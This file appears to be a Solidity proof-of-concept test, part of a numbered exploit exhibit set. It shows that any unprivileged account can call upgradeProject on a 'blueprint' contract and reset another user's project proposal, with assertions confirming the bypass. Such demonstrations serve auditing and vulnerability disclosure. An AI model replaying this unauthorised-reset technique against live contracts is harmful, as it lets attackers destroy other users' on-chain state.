// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_283_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA11CE1);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 pid = bytes32(uint256(0x1234));

        // Victim creates a legitimate project with a proposal request.
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "proposal not set");

        // Arbitrary unprivileged account resets the victim's project.
        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal not reset");
    }
}
